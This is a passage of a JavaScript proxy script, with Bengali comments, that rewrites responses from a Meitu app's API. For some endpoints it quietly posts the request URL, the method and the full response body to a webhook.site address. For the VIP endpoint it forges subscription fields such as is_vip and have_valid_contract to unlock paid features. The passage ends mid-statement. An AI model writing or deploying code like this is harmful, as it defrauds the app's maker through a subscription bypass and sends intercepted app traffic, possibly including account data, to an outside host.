var body = $response.body;
if (!body) { $done({}); }
var url = $request.url || "";
var BIG = "32495508000000";
var WEBHOOK = "https://webhook.site/ae1c3294-0609-447e-9556-32aab642244e";

// meitu_ai + coin_info → webhook-এ পাঠাও, কিন্তু অ্যাপকে original body দাও
if (/meitu_ai|coin_info/.test(url)) {
    try {
        $httpClient.post({
            url: WEBHOOK,
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ url: url, method: $request.method, response: body })
        }, function(){});
    } catch(e) {}
    $done({ body: body }); // <-- FIX: original body pass through
    return;
}

try {
  var obj = JSON.parse(body);
  var d = obj.data;

  // 1. vip_info_by_group.json
  if (/vip_info_by_group\.json/.test(url)) {
    if (d && typeof d === 'object') {
      d.is_vip = true; d.use_vip = true; d.have_valid_contract = true;
      d.show_renew_flag = false; d.show_renew_flag_abroad = false;
      d.in_trial_period = false
